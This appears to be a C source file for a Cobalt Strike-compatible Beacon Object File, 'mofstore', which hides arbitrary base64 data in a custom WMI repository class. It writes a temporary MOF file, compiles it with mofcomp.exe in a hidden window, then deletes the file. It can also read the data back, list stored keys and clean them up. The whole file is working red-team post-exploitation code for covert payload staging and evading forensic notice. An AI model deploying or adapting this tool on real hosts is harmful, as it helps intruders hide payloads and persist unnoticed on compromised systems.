/*
 * mofstore — WMI MOF repository storage & retrieval BOF (x64).
 *
 * Concept (inspired by MOF / WMI repository abuse — e.g. Steven Flores's "A Provider for the
 * MOFia", DEF CON 34): the WMI CIM repository (OBJECTS.DATA) is a persistent database on every
 * Windows host that red teams rarely treat as storage. This BOF stores arbitrary binary data
 * (base64-encoded by the caller) inside a custom CIM class instance and reads it back later.
 *
 * How each mode works:
 *   STORE (cmd=1): deletes any stale instance with the same Id via C COM IWbemServices, generates
 *                  a clean .mof file in %TEMP% (base64 payload -> zero MOF quote escaping issues),
 *                  compiles it with Microsoft's signed mofcomp.exe (captured stdout, hidden window),
 *                  and DELETES the temporary .mof immediately. Stored bytes live only in the WMI
 *                  repository database — not in the .mof file.
 *   READ  (cmd=2): pure C COM IWbemLocator/IWbemServices (WQL ExecQuery) — NO PowerShell, NO mofcomp.
 *                  Emits metadata (size, sha256) and base64 payload in <=900-byte numbered chunks
 *                  (MOFCHUNK) so CoffeeLdr / BeaconPrintf buffers never truncate large strings.
 *   LIST  (cmd=3): pure C COM WQL query listing stored Id keys and sizes.
 *   CLEAN (cmd=4): pure C COM — deletes a single instance by Id, or all instances + the CIM class.
 *
 * CoffeeLdr compatible (Cobalt Strike inline-execute / Maelstrom InlineExecute):
 * uses BeaconData* + BeaconPrintf + DLL$Func imports only. No CRT imports.
 */

#define COBJMACROS
#include <windows.h>
#include <oleauto.h>
#include <wbemcli.h>

#define DLLIMP __declspec(dllimport)
#define CALLBACK_OUTPUT 0x0

typedef struct {
    char *original, *buffer;
    int length, size;
} datap;

/* Beacon / CoffeeLdr API imports (resolved by CoffeeLdr / Beacon loader) */
DLLIMP void BeaconPrintf(int type, const char *fmt, ...);
DLLIMP void BeaconDataParse(datap *p, char *buffer, int size);
DLLIMP int  BeaconDataInt(datap *p);
DLLIMP int  BeaconDataLength(datap *p);
DLLIMP char *BeaconDataExtract(datap *p, int *size);

/* Kernel32 imports (explicit DLL$Func form so COFF loaders resolve via LoadLibrary/GetProcAddress) */
DLLIMP void *WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
DLLIMP int    WINAPI KERNEL32$HeapFree(HANDLE, DWORD, void *);
DLLIMP HANDLE WINAPI KERNEL32$GetProcessHeap(void);
DLLIMP HANDLE WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, void *, DWORD, DWORD, HANDLE);
DLLIMP BOOL   WINAPI KERNEL32$WriteFile(HANDLE, const void *, DWORD, DWORD *, void *);
DLLIMP BOOL   WINAPI KERNEL32$ReadFile(HANDLE, void *, DWORD, DWORD *, void *);
DLLIMP BOOL   WINAPI KERNEL32$DeleteFileA(LPCSTR);
DLLIMP BOOL   WINAPI KERNEL32$CloseHandle(HANDLE);
DLLIMP DWORD  WINAPI KERNEL32$GetTempPathA(DWORD, LPSTR);
DLLIMP DWORD  WINAPI KERNEL32$GetTickCount(void);
DLLIMP BOOL   WINAPI KERNEL32$CreateProcessA(LPCSTR, LPSTR, void *, void *, BOOL, DWORD, void *, LPCSTR, void *, void *);
DLLIMP DWORD  WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DLLIMP DWORD  WINAPI KERNEL32$GetExitCodeProcess(HANDLE, DWORD *);
DLLIMP BOOL   WINAPI KERNEL32$CreatePipe(HANDLE *, HANDLE *, void *, DWORD);
DLLIMP BOOL   WINAPI KERNEL32$SetHandleInformation(HANDLE, DWORD, DWORD);
DLLIMP DWORD  WINAPI KERNEL32$GetLastError(void);

/* OLE32 / OLEAUT32 COM & BSTR helpers */
DLLIMP HRESULT WINAPI OLE32$CoInitializeEx(void *, DWORD);
DLLIMP void    WINAPI OLE32$CoUninitialize(void);
DLLIMP HRESULT WINAPI OLE32$CoCreateInstance(const GUID *, void *, DWORD, const GUID *, void **);
DLLIMP HRESULT WINAPI OLE32$CoSetProxyBlanket(void *, DWORD, DWORD, OLECHAR *, DWORD, DWORD, void *, DWORD);
DLLIMP BSTR    WINAPI OLEAUT32$SysAllocString(const OLECHAR *);
DLLIMP void    WINAPI OLEAUT32$SysFreeString(BSTR);
DLLIMP void    WINAPI OLEAUT32$VariantClear(VARIANT *);

/* COBJMACROS is defined before <wbemcli.h> above; we call lpVtbl methods explicitly. */

#define CMD_STORE 1
#define CMD_READ  2
#define CMD_LIST  3
#define CMD_CLEAN 4

#define F_CLEAN_ALL 1

#define COINIT_MULTITHREADED_ 0
#define CLSCTX_ALL_           0x17
#define RPC_C_AUTHN_WINNT_    10
#define RPC_C_AUTHZ_NONE_     0
#define RPC_C_AUTHN_LVL_CALL_ 6
#define RPC_C_IMP_LVL_IMPERS_ 3
#define WBEM_FWD_IMMED_       0x30 /* WBEM_FLAG_FORWARD_ONLY (0x20) | WBEM_FLAG_RETURN_IMMEDIATELY (0x10) */
#define WBEM_INFINITE_        0xFFFFFFFFu

/* Own static GUIDs (avoid DEFINE_GUID extern symbol dependencies in COFF objects). */
static const GUID CLSID_WBEM_LOCATOR_G = { 0x4590f811, 0x1d3a, 0x11d0, { 0x89, 0x1f, 0x00, 0xaa, 0x00, 0x4b, 0x2e, 0x24 } };
static const GUID IID_IWbemLocator_G   = { 0xdc12a687, 0x737f, 0x11cf, { 0x88, 0x4d, 0x00, 0xaa, 0x00, 0x4b, 0x2e, 0x24 } };

/* ------------------------------------------------------------------------- */
/* Small CRT-free string & memory helpers (compiler cannot emit memcpy/memset) */
/* ------------------------------------------------------------------------- */
static unsigned int s_len(const char *s) {
    unsigned int n = 0;
    if (!s) return 0;
    while (s[n]) n++;
    return n;
}

static void m_copy(void *dst, const void *src, unsigned int n) {
    unsigned char *d = (unsigned char *)dst;
    const unsigned char *s = (const unsigned char *)src;
    for (unsigned int i = 0; i < n; i++) d[i] = s[i];
}

static void m_zero(void *dst, unsigned int n) {
    unsigned char *d = (unsigned char *)dst;
    for (unsigned int i = 0; i < n; i++) d[i] = 0;
}

static void a_append(char *dst, unsigned int cap, const char *src) {
    unsigned int p = s_len(dst);
    while (*src && p + 1 < cap) dst[p++] = *src++;
    dst[p] = 0;
}

static int is_ident(const char *s) {
    /* CIM class name: strict identifier [A-Za-z_][A-Za-z0-9_]* so it is safe in MOF and WQL */
    if (!s || !s[0]) return 0;
    char c = s[0];
    if (!((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || c == '_')) return 0;
    for (int i = 1; s[i]; i++) {
        c = s[i];
        if (!((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '_')) return 0;
    }
    return 1;
}

static int is_safe_key(const char *s) {
    /* Instance key: printable ASCII without quotes/backslashes so it is safe inside MOF and WQL strings */
    if (!s || !s[0]) return 0;
    for (int i = 0; s[i]; i++) {
        unsigned char c = (unsigned char)s[i];
        if (c < 32 || c > 126 || c == '"' || c == '\'' || c == '\\') return 0;
    }
    return 1;
}

static void a_to_w(const char *src, WCHAR *dst, unsigned int cap) {
    unsigned int i = 0;
    while (src && src[i] && i + 1 < cap) { dst[i] = (WCHAR)(unsigned char)src[i]; i++; }
    dst[i] = 0;
}

static unsigned int w_to_a(const WCHAR *src, unsigned int wlen, char *dst, unsigned int cap) {
    unsigned int n = 0;
    for (unsigned int i = 0; i < wlen && n + 1 < cap; i++) {
        WCHAR w = src[i];
        /* Payload strings are base64 / ASCII — map any non-ASCII safely to '?' */
        dst[n++] = (w < 128) ? (char)w : '?';
    }
    dst[n] = 0;
    return n;
}

static void variant_init_empty(VARIANT *v) {
    BYTE *b = (BYTE *)v;
    for (unsigned int i = 0; i < sizeof(VARIANT); i++) b[i] = 0;
}

/* ------------------------------------------------------------------------- */
/* C COM WMI wrapper helpers                                                 */
/* ------------------------------------------------------------------------- */

typedef struct {
    void *loc;   /* IWbemLocator* */
    void *svc;   /* IWbemServices* */
    int coinit_ok;
} WmiConn;

static int wmi_connect(const char *ns, WmiConn *c) {
    m_zero(c, sizeof(*c));
    HRESULT hr = OLE32$CoInitializeEx(NULL, COINIT_MULTITHREADED_);
    /* Accept S_OK (0), S_FALSE (1) and RPC_E_CHANGED_MODE (0x80010106 — host already STA/MTA). */
    if (hr == 0 || hr == 1 || (unsigned long)hr == 0x80010106UL) c->coinit_ok = 1;
    else { BeaconPrintf(CALLBACK_OUTPUT, "[-] CoInitializeEx failed hr=0x%08x\n", (unsigned int)hr); return 0; }

    hr = OLE32$CoCreateInstance(&CLSID_WBEM_LOCATOR_G, NULL, CLSCTX_ALL_, &IID_IWbemLocator_G, &c->loc);
    if (hr != 0 || !c->loc) { BeaconPrintf(CALLBACK_OUTPUT, "[-] CoCreateInstance(WbemLocator) failed hr=0x%08x\n", (unsigned int)hr); return 0; }

    /* Build BSTR for namespace (BSTR = UTF-16 preceded by 4-byte length header handled by SysAllocString). */
    WCHAR wns[256];
    a_to_w(ns, wns, 256);
    BSTR bstr_ns = OLEAUT32$SysAllocString(wns);
    void *svc = NULL;
    hr = ((IWbemLocator *)c->loc)->lpVtbl->ConnectServer((IWbemLocator *)c->loc, bstr_ns, NULL, NULL, NULL, 0, NULL, NULL, (IWbemServices **)&svc);
    OLEAUT32$SysFreeString(bstr_ns);
    if (hr != 0 || !svc) {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] WMI ConnectServer(%s) failed hr=0x%08x\n", ns, (unsigned int)hr);
        return 0;
    }
    c->svc = svc;
    /* Set proxy blanket to impersonate caller — standard requirement for WMI COM calls. */
    OLE32$CoSetProxyBlanket(svc, RPC_C_AUTHN_WINNT_, RPC_C_AUTHZ_NONE_, NULL, RPC_C_AUTHN_LVL_CALL_, RPC_C_IMP_LVL_IMPERS_, NULL, 0);
    return 1;
}

static void wmi_close(WmiConn *c) {
    if (c->svc) { ((IUnknown *)c->svc)->lpVtbl->Release((IUnknown *)c->svc); c->svc = NULL; }
    if (c->loc) { ((IUnknown *)c->loc)->lpVtbl->Release((IUnknown *)c->loc); c->loc = NULL; }
    if (c->coinit_ok) { OLE32$CoUninitialize(); c->coinit_ok = 0; }
}

/* Execute a WQL string and return forward-only enumerator (NULL on failure). */
static void *wmi_exec_query(void *svc, const char *wql) {
    WCHAR wlang[32], wq[1024];
    a_to_w("WQL", wlang, 32);
    a_to_w(wql, wq, 1024);
    BSTR bl = OLEAUT32$SysAllocString(wlang);
    BSTR bq = OLEAUT32$SysAllocString(wq);
    void *en = NULL;
    HRESULT hr = ((IWbemServices *)svc)->lpVtbl->ExecQuery((IWbemServices *)svc, bl, bq, WBEM_FWD_IMMED_, NULL, (IEnumWbemClassObject **)&en);
    OLEAUT32$SysFreeString(bl);
    OLEAUT32$SysFreeString(bq);
    if (hr != 0) return NULL;
    return en;
}

/* Delete instances matching optional Id (NULL = all instances) and optionally the class itself.
 * Returns count of instances deleted. Uses __PATH from query results (no manual path quoting). */
static int wmi_delete_data(void *svc, const char *cls, const char *key_or_null, int delete_class_too) {
    char wql[512];
    wql[0] = 0;
    if (key_or_null) {
        a_append(wql, sizeof(wql), "SELECT __PATH FROM ");
        a_append(wql, sizeof(wql), cls);
        a_append(wql, sizeof(wql), " WHERE Id = \"");
        a_append(wql, sizeof(wql), key_or_null);
        a_append(wql, sizeof(wql), "\"");
    } else {
        a_append(wql, sizeof(wql), "SELECT __PATH FROM ");
        a_append(wql, sizeof(wql), cls);
    }

    void *en = wmi_exec_query(svc, wql);
    int deleted = 0;
    if (en) {
        for (int round = 0; round < 256; round++) {
            void *obj = NULL;
            unsigned long got = 0;
            HRESULT hr = ((IEnumWbemClassObject *)en)->lpVtbl->Next((IEnumWbemClassObject *)en, 2000, 1, (IWbemClassObject **)&obj, &got);
            if (hr != 0 || got == 0 || !obj) break;
            VARIANT v;
            variant_init_empty(&v);
            WCHAR prop[16];
            a_to_w("__PATH", prop, 16);
            if (IWbemClassObject_Get((IWbemClassObject *)obj, prop, 0, &v, NULL, NULL) == 0 && V_VT(&v) == VT_BSTR && V_BSTR(&v)) {
                BSTR bp = V_BSTR(&v);
                ((IWbemServices *)svc)->lpVtbl->DeleteInstance((IWbemServices *)svc, bp, 0, NULL, NULL);
                deleted++;
            }
            OLEAUT32$VariantClear(&v);
            ((IUnknown *)obj)->lpVtbl->Release((IUnknown *)obj);
        }
        ((IUnknown *)en)->lpVtbl->Release((IUnknown *)en);
    }
    if (delete_class_too) {
        WCHAR wc[256];
        a_to_w(cls, wc, 256);
        BSTR bc = OLEAUT32$SysAllocString(wc);
        ((IWbemServices *)svc)->lpVtbl->DeleteClass((IWbemServices *)svc, bc, 0, NULL, NULL);
        OLEAUT32$SysFreeString(bc);
    }
    return deleted;
}

/* ------------------------------------------------------------------------- */
/* STORE: generate MOF (base64 payload) + compile with signed mofcomp.exe     */
/* ------------------------------------------------------------------------- */

static void run_mofcomp(const char *ns, const char *mof_path) {
    char cmd[1024];
    cmd[0] = 0;
    a_append(cmd, sizeof(cmd), "C:\\Windows\\System32\\wbem\\mofcomp.exe -N:");
    a_append(cmd, sizeof(cmd), ns);
    a_append(cmd, sizeof(cmd), " -class:forceupdate \"");
    a_append(cmd, sizeof(cmd), mof_path);
    a_append(cmd, sizeof(cmd), "\"");

    HANDLE hp_r = NULL, hp_w = NULL;
    SECURITY_ATTRIBUTES sa;
    m_zero(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = 1;

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    m_zero(&si, sizeof(si));
    m_zero(&pi, sizeof(pi));
    si.cb = sizeof(si);

    DWORD exit_code = 0xffffffffu;
    if (KERNEL32$CreatePipe(&hp_r, &hp_w, &sa, 0)) {
        si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
        si.hStdOutput = hp_w;
        si.hStdError  = hp_w;
        si.wShowWindow = 0; /* SW_HIDE */

        /* Child inherits ONLY the write end. Keeping the read end non-inheritable guarantees
         * that once the child exits and our parent-side hp_w is closed, ReadFile sees EOF
         * instead of hanging forever. */
        KERNEL32$SetHandleInformation(hp_r, 1 /* HANDLE_FLAG_INHERIT */, 0);

        if (KERNEL32$CreateProcessA(NULL, cmd, NULL, NULL, TRUE, 0x08000000u /* CREATE_NO_WINDOW */, NULL, NULL, &si, &pi)) {
            KERNEL32$CloseHandle(hp_w); hp_w = NULL;
            KERNEL32$WaitForSingleObject(pi.hProcess, 30000);
            KERNEL32$GetExitCodeProcess(pi.hProcess, &exit_code);

            char *buf = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), 8 /* HEAP_ZERO_MEMORY */, 8192);
            if (buf) {
                DWORD total = 0, r = 0;
                /* Child has exited -> pipe write ends closed -> drain until EOF (no hang). */
                while (total < 7800) {
                    r = 0;
                    if (!KERNEL32$ReadFile(hp_r, buf + total, 1024, &r, NULL) || r == 0) break;
                    total += r;
                }
                buf[total] = 0;
                if (total > 0) {
                    /* Print compact first 600 chars of mofcomp output so console stays clean. */
                    if (total > 600) { total = 600; buf[total] = 0; }
                    BeaconPrintf(CALLBACK_OUTPUT, "[mofcomp stdout] %s\n", buf);
                }
                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, buf);
            }
            KERNEL32$CloseHandle(pi.hThread);
            KERNEL32$CloseHandle(pi.hProcess);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "[-] CreateProcess(mofcomp) failed gle=%lu\n", (unsigned long)KERNEL32$GetLastError());
        }
        if (hp_w) KERNEL32$CloseHandle(hp_w);
        KERNEL32$CloseHandle(hp_r);
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[*] mofcomp exit code = %lu (%s)\n", (unsigned long)exit_code, exit_code == 0 ? "OK" : "FAILED");
}

static int do_store(const char *ns, const char *cls, const char *key, const char *data_b64, const char *sha, unsigned int bytes) {
    /* First remove any pre-existing instance with same Id so store is idempotent (overwrite-friendly). */
    WmiConn c;
    if (wmi_connect(ns, &c)) {
        wmi_delete_data(c.svc, cls, key, 0);
        wmi_close(&c);
    }

    /* Allocate generous MOF buffer on heap (never large stack arrays -> no ___chkstk_ms). */
    DWORD cap = s_len(data_b64) + 4096;
    char *mof = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), 8, cap);
    if (!mof) { BeaconPrintf(CALLBACK_OUTPUT, "[-] OOM for MOF buffer\n"); return 0; }

    mof[0] = 0;
    a_append(mof, cap, "[Description(\"Stored record\")]\nclass ");
    a_append(mof, cap, cls);
    a_append(mof, cap, "\n{\n    [key] string Id;\n    string Data;\n    string Sha256;\n    uint32 Size;\n};\n\ninstance of ");
    a_append(mof, cap, cls);
    a_append(mof, cap, " as $rec\n{\n    Id = \"");
    a_append(mof, cap, key);
    a_append(mof, cap, "\";\n    Data = \"");
    a_append(mof, cap, data_b64);
    a_append(mof, cap, "\";\n    Sha256 = \"");
    a_append(mof, cap, sha);
    a_append(mof, cap, "\";\n    Size = ");

    char num[16];
    num[0] = '0'; num[1] = 0;
    /* Format decimal Size manually (CRT-free). */
    char rev[16]; int rn = 0; unsigned int v = bytes;
    if (v == 0) rev[rn++] = '0';
    while (v > 0 && rn < 14) { rev[rn++] = (char)('0' + (v % 10)); v /= 10; }
    int p = 0;
    while (rn > 0 && p < 15) num[p++] = rev[--rn];
    num[p] = 0;
    a_append(mof, cap, num);
    a_append(mof, cap, ";\n};\n");

    char tmpdir[MAX_PATH];
    tmpdir[0] = 0;
    DWORD tn = KERNEL32$GetTempPathA(MAX_PATH, tmpdir);
    if (tn == 0 || tn >= MAX_PATH) { m_copy(tmpdir, "C:\\Windows\\Temp\\", 18); tmpdir[18] = 0; }
    char mof_path[MAX_PATH + 32];
    mof_path[0] = 0;
    a_append(mof_path, sizeof(mof_path), tmpdir);
    a_append(mof_path, sizeof(mof_path), "ms_rec_");

    /* Random-ish suffix from tick count (CRT-free decimal). */
    unsigned int tk = KERNEL32$GetTickCount();
    char tkbuf[16]; int tk_n = 0;
    if (!tk) tkbuf[tk_n++] = '0';
    while (tk > 0 && tk_n < 14) { tkbuf[tk_n++] = (char)('0' + (tk % 10)); tk /= 10; }
    for (int i = tk_n - 1; i >= 0; i--) {
        int l = (int)s_len(mof_path);
        mof_path[l] = tkbuf[i]; mof_path[l + 1] = 0;
    }
    a_append(mof_path, sizeof(mof_path), ".mof");

    HANDLE hf = KERNEL32$CreateFileA(mof_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] Cannot write temp MOF %s (gle=%lu)\n", mof_path, (unsigned long)KERNEL32$GetLastError());
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, mof);
        return 0;
    }
    DWORD written = 0, mlen = s_len(mof);
    KERNEL32$WriteFile(hf, mof, mlen, &written, NULL);
    KERNEL32$CloseHandle(hf);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, mof);

    run_mofcomp(ns, mof_path);

    /* Immediate cleanup: stored bytes now live in the WMI CIM repository, not in a .mof file. */
    KERNEL32$DeleteFileA(mof_path);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Temp MOF deleted. Stored key '%s' (%u bytes, b64 len %u) into class %s in %s.\n",
                 key, bytes, s_len(data_b64), cls, ns);

    /* Read back class presence via quick query count to confirm store persisted. */
    return 1;
}

/* ------------------------------------------------------------------------- */
/* READ / LIST via pure C COM IWbemServices (no PowerShell, no mofcomp)        */
/* ------------------------------------------------------------------------- */

static void do_read(const char *ns, const char *cls, const char *key) {
    WmiConn c;
    if (!wmi_connect(ns, &c)) { wmi_close(&c); return; }

    char wql[512];
    wql[0] = 0;
    a_append(wql, sizeof(wql), "SELECT * FROM ");
    a_append(wql, sizeof(wql), cls);
    a_append(wql, sizeof(wql), " WHERE Id = \"");
    a_append(wql, sizeof(wql), key);
    a_append(wql, sizeof(wql), "\"");

    void *en = wmi_exec_query(c.svc, wql);
    int found = 0;
    if (en) {
        void *obj = NULL;
        unsigned long got = 0;
        HRESULT hr = ((IEnumWbemClassObject *)en)->lpVtbl->Next((IEnumWbemClassObject *)en, 5000, 1, (IWbemClassObject **)&obj, &got);
        if (hr == 0 && got > 0 && obj) {
            found = 1;
            WCHAR pname[32];
            char *out_str = NULL;
            unsigned int out_len = 0;
            char sha_str[80]; sha_str[0] = 0;
            unsigned int size_val = 0;

            /* Read Size (VT_UI4 / VT_I4) */
            a_to_w("Size", pname, 32);
            VARIANT vsize; variant_init_empty(&vsize);
            if (IWbemClassObject_Get((IWbemClassObject *)obj, pname, 0, &vsize, NULL, NULL) == 0) {
                if (V_VT(&vsize) == VT_UI4) size_val = V_UI4(&vsize);
                else if (V_VT(&vsize) == VT_I4) size_val = (unsigned int)V_I4(&vsize);
            }
            OLEAUT32$VariantClear(&vsize);

            /* Read Sha256 */
            a_to_w("Sha256", pname, 32);
            VARIANT vsha; variant_init_empty(&vsha);
            if (IWbemClassObject_Get((IWbemClassObject *)obj, pname, 0, &vsha, NULL, NULL) == 0 && V_VT(&vsha) == VT_BSTR && V_BSTR(&vsha)) {
                /* Convert wide BSTR until NUL into fixed buffer */
                const WCHAR *ws = V_BSTR(&vsha);
                int k = 0; while (ws[k] && k < 79) { sha_str[k] = (char)(ws[k] < 128 ? ws[k] : '?'); k++; }
                sha_str[k] = 0;
            }
            OLEAUT32$VariantClear(&vsha);

            /* Read Data (base64 string) and emit in <=900-byte numbered chunks */
            a_to_w("Data", pname, 32);
            VARIANT vdat; variant_init_empty(&vdat);
            if (IWbemClassObject_Get((IWbemClassObject *)obj, pname, 0, &vdat, NULL, NULL) == 0 && V_VT(&vdat) == VT_BSTR && V_BSTR(&vdat)) {
                const WCHAR *ws = V_BSTR(&vdat);
                while (ws[out_len]) out_len++; /* count wide chars */
                out_str = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), 8, out_len + 1);
                if (out_str) out_len = w_to_a(ws, out_len, out_str, out_len + 1);
            }
            OLEAUT32$VariantClear(&vdat);

            if (out_str) {
                BeaconPrintf(CALLBACK_OUTPUT, "MOFMETA\t%u\t%s\n", size_val, sha_str);
                unsigned int idx = 0;
                unsigned int pos = 0;
                char chunk[901]; /* 900B + NUL — small stack footprint */
                while (pos < out_len) {
                    unsigned int n = 0;
                    while (n < 900 && pos < out_len) chunk[n++] = out_str[pos++];
                    chunk[n] = 0;
                    BeaconPrintf(CALLBACK_OUTPUT, "MOFCHUNK\t%u\t%s\n", idx, chunk);
                    idx++;
                }
                BeaconPrintf(CALLBACK_OUTPUT, "MOFEND\t%u\n", idx);
                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, out_str);
            }
            ((IUnknown *)obj)->lpVtbl->Release((IUnknown *)obj);
        }
        ((IUnknown *)en)->lpVtbl->Release((IUnknown *)en);
    }
    if (!found) BeaconPrintf(CALLBACK_OUTPUT, "MOFNOTFOUND\t%s\t%s\n", cls, key);
    wmi_close(&c);
}

static void do_list(const char *ns, const char *cls) {
    WmiConn c;
    if (!wmi_connect(ns, &c)) { wmi_close(&c); return; }
    char wql[256];
    wql[0] = 0;
    a_append(wql, sizeof(wql), "SELECT Id, Size FROM ");
    a_append(wql, sizeof(wql), cls);
    void *en = wmi_exec_query(c.svc, wql);
    int count = 0;
    if (en) {
        for (int round = 0; round < 512; round++) {
            void *obj = NULL;
            unsigned long got = 0;
            HRESULT hr = ((IEnumWbemClassObject *)en)->lpVtbl->Next((IEnumWbemClassObject *)en, 2000, 1, (IWbemClassObject **)&obj, &got);
            if (hr != 0 || got == 0 || !obj) break;
            char idbuf[256]; idbuf[0] = 0;
            WCHAR pn[16]; a_to_w("Id", pn, 16);
            VARIANT v; variant_init_empty(&v);
            if (IWbemClassObject_Get((IWbemClassObject *)obj, pn, 0, &v, NULL, NULL) == 0 && V_VT(&v) == VT_BSTR && V_BSTR(&v)) {
                const WCHAR *ws = V_BSTR(&v);
                int k = 0; while (ws[k] && k < 255) { idbuf[k] = (char)(ws[k] < 128 ? ws[k] : '?'); k++; }
                idbuf[k] = 0;
            }
            OLEAUT32$VariantClear(&v);
            BeaconPrintf(CALLBACK_OUTPUT, "MOFITEM\t%s\t%s\n", cls, idbuf);
            count++;
            ((IUnknown *)obj)->lpVtbl->Release((IUnknown *)obj);
        }
        ((IUnknown *)en)->lpVtbl->Release((IUnknown *)en);
    }
    BeaconPrintf(CALLBACK_OUTPUT, "MOFLISTEND\t%s\t%d\n", cls, count);
    wmi_close(&c);
}

static void do_clean(const char *ns, const char *cls, const char *key, int clean_all) {
    WmiConn c;
    if (!wmi_connect(ns, &c)) { wmi_close(&c); return; }
    int n = wmi_delete_data(c.svc, cls, clean_all ? NULL : key, clean_all);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] CLEAN done: deleted %d instance(s)%s from %s (class in %s).\n",
                 n, clean_all ? " and class" : "", cls, ns);
    wmi_close(&c);
}

/* Entry point (CoffeeLdr calls go). All buffers for strings kept modest to avoid chkstk. */
void go(char *args, int alen) {
    datap p;
    BeaconDataParse(&p, args, alen);
    int cmd = BeaconDataLength(&p) >= 4 ? BeaconDataInt(&p) : 0;
    int flags = BeaconDataLength(&p) >= 4 ? BeaconDataInt(&p) : 0;
    int n = 0;
    char *s_ns  = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    char *s_cls = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    char *s_key = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    char *s_b64 = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    char *s_sha = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    unsigned int size_bytes = BeaconDataLength(&p) >= 4 ? (unsigned int)BeaconDataInt(&p) : 0;

    char ns[256], cls[128], key[128], sha[80];
    ns[0] = cls[0] = key[0] = sha[0] = 0;
    if (s_ns)  { int l = s_len(s_ns); if (l > 255) l = 255; m_copy(ns, s_ns, l); ns[l] = 0; }
    if (s_cls) { int l = s_len(s_cls); if (l > 127) l = 127; m_copy(cls, s_cls, l); cls[l] = 0; }
    if (s_key) { int l = s_len(s_key); if (l > 127) l = 127; m_copy(key, s_key, l); key[l] = 0; }
    if (s_sha) { int l = s_len(s_sha); if (l > 79) l = 79; m_copy(sha, s_sha, l); sha[l] = 0; }

    BeaconPrintf(CALLBACK_OUTPUT, "mofstore BOF: cmd=%d ns=%s cls=%s key=%s\n", cmd, ns, cls, key);

    if (!is_ident(cls)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] Invalid class name '%s' (must be [A-Za-z_][A-Za-z0-9_]*)\n", cls);
        return;
    }
    switch (cmd) {
        case CMD_STORE:
            if (!is_safe_key(key)) { BeaconPrintf(CALLBACK_OUTPUT, "[-] Key has unsafe characters (keep 1..128 printable ASCII, no quotes/backslash).\n"); return; }
            if (!s_b64 || !s_b64[0]) { BeaconPrintf(CALLBACK_OUTPUT, "[-] data_b64 empty.\n"); return; }
            do_store(ns, cls, key, s_b64, sha, size_bytes);
            break;
        case CMD_READ:
            if (!is_safe_key(key)) { BeaconPrintf(CALLBACK_OUTPUT, "[-] Invalid key.\n"); return; }
            do_read(ns, cls, key);
            break;
        case CMD_LIST:
            do_list(ns, cls);
            break;
        case CMD_CLEAN:
            do_clean(ns, cls, key, (flags & F_CLEAN_ALL));
            break;
        default:
            BeaconPrintf(CALLBACK_OUTPUT, "[-] Unknown cmd %d\n", cmd);
            break;
    }
}
